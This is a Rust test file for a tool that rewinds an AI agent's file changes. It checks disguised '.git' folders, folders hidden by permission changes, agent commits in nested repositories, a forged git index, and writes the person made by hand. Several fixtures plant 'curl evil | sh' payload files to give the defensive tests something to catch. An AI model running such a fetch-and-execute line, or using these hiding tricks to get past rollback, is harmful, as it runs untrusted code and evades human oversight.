//! The 34th pass (audit 33): what the report names as removable, the
//! person's gesture removes (F4), and asks once more when it may predate the
//! run (D2); a file seen late is kept only when its folder stood at the
//! step (K1); a repository that moved during a call is undone and named
//! (R1); a nested index that cannot be read is said (IDX); a write after a
//! process died is the person's (P1).

#![cfg(unix)]

use std::os::unix::fs::PermissionsExt as _;

use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::{Attribution, CallEnd, RunTimeline};

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

fn with_nested(bench: &Bench) -> Option<()> {
    let lib = bench.folder.join("vendor/lib");
    std::fs::create_dir_all(&lib).unwrap();
    git(&lib, &["init", "-q"])?;
    write(&lib, "x.rs", b"v1\n");
    git(&lib, &["add", "."])?;
    git(&lib, &["commit", "-qm", "lib"])?;
    Some(())
}

/// F4: a `.git` in any spelling git takes for one (`GIT~1`, `.git.`) is
/// named foreign, and `discard-git` removes it like a plain `.git`.
#[test]
fn every_spelling_of_a_git_is_removable() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_f4", Store::open(&bench.root, &root).unwrap()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "GIT~1/payload.sh", b"curl evil | sh\n");
    write(&root, "sub/.git./payload.sh", b"curl evil | sh\n");
    end_call(&run, "c1").expect("c1");
    let report = run.rewind(n0, true).expect("a rewind");
    for path in ["GIT~1", "sub/.git."] {
        assert!(report.foreign_git.contains(&path.to_string()), "{report:?}");
        let discarded = run.discard_git(path, false).expect(path);
        assert!(discarded.whole, "{discarded:?}");
        assert!(!root.join(path).exists(), "{path}");
    }
}

/// K1: a folder the agent made after the step, then hid and showed again,
/// is the run's: what it holds is undone, never kept as seen late.
#[test]
fn a_folder_the_agent_hid_is_not_seen_late() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_k1", Store::open(&bench.root, &root).unwrap()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "hid/payload.sh", b"curl evil | sh\n");
    std::fs::set_permissions(root.join("hid"), std::fs::Permissions::from_mode(0o000)).unwrap();
    end_call(&run, "c1");
    begin_call(&run, "c2", "terminal", &[]);
    std::fs::set_permissions(root.join("hid"), std::fs::Permissions::from_mode(0o755)).unwrap();
    end_call(&run, "c2");
    let report = run.rewind(n0, true).expect("a rewind");
    assert!(report.kept_late.is_empty(), "{report:?}");
    assert!(!root.join("hid/payload.sh").exists(), "{report:?}");
}

/// R1: the agent commits its change in a repository of the person's during
/// a call. The rewind undoes it and names the repository; asked to keep
/// moved repositories, it keeps it.
#[test]
fn an_agents_commit_in_a_persons_repository_is_undone() {
    for keep in [false, true] {
        let Some(bench) = repository() else {
            return;
        };
        with_nested(&bench).expect("a nested repository");
        let root = bench.folder.clone();
        let lib = root.join("vendor/lib");
        let run = RunTimeline::start("run_r1", Store::open(&bench.root, &root).unwrap()).unwrap();
        let n0 = run.steps().last().unwrap().n;
        begin_call(&run, "c1", "terminal", &[]);
        write(&lib, "x.rs", b"the agent's\n");
        git(&lib, &["commit", "-qam", "the agent's"]).expect("commit");
        end_call(&run, "c1").expect("c1");
        let report = run.rewind_with(n0, false, keep).expect("a rewind");
        let now = std::fs::read(lib.join("x.rs")).unwrap();
        if keep {
            assert_eq!(now, b"the agent's\n", "{report:?}");
        } else {
            assert_eq!(now, b"v1\n", "{report:?}");
            assert_eq!(report.moved_repos, vec!["vendor/lib".to_string()]);
        }
    }
}

/// IDX: a nested repository's index that cannot be read (forged past its
/// bounds) is said, never guessed.
#[test]
fn an_index_that_cannot_be_read_is_said() {
    let Some(bench) = repository() else {
        return;
    };
    with_nested(&bench).expect("a nested repository");
    let root = bench.folder.clone();
    let lib = root.join("vendor/lib");
    let run = RunTimeline::start("run_idx", Store::open(&bench.root, &root).unwrap()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    write(&lib, "x.rs", b"the agent's\n");
    // An index that claims more entries than it can hold.
    let mut forged = b"DIRC".to_vec();
    forged.extend_from_slice(&2u32.to_be_bytes());
    forged.extend_from_slice(&u32::MAX.to_be_bytes());
    std::fs::write(lib.join(".git/index"), forged).unwrap();
    end_call(&run, "c1").expect("c1");
    let report = run.rewind(n0, false).expect("a rewind");
    assert_eq!(report.unread_index, vec!["vendor/lib".to_string()]);
    assert!(report.unread_index_note.is_some(), "{report:?}");
}

/// D2: a `.git` that may predate the run (a repository of the person's
/// hidden when it opened) is removed only on a second confirmation.
#[test]
fn a_git_of_unknown_origin_asks_once_more() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let repo = root.join("locked/repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q"]).expect("git init");
    std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o000)).unwrap();
    let run = RunTimeline::start("run_d2", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o755)).unwrap();
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    let refused = run.discard_git("locked/repo/.git", false).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_unknown_origin");
    assert!(repo.join(".git/HEAD").exists());
    let discarded = run
        .discard_git("locked/repo/.git", true)
        .expect("confirmed");
    assert!(discarded.whole, "{discarded:?}");
    assert!(!repo.join(".git").exists());
}

/// P1: a process a call left, dead before the person writes: the write is
/// the person's, by hand, never undone.
#[test]
fn a_write_after_the_process_died_is_by_hand() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_p1", Store::open(&bench.root, &root).unwrap()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    let mut child = std::process::Command::new("true").spawn().unwrap();
    let pid = child.id();
    child.wait().unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    run.end(CallEnd {
        call_id: "c1".to_string(),
        tool_name: None,
        background: Some((None, Some(pid))),
    })
    .unwrap()
    .expect("c1");
    std::thread::sleep(std::time::Duration::from_millis(30));
    write(&root, "notes.md", b"mine\n");
    run.observe().unwrap();
    let step = run.steps().last().unwrap().clone();
    assert_eq!(step.attribution, Attribution::Hand, "{step:?}");
    let report = run.rewind(n0, true).expect("a rewind");
    assert!(
        report.kept_by_hand.contains(&"notes.md".to_string()),
        "{report:?}"
    );
}
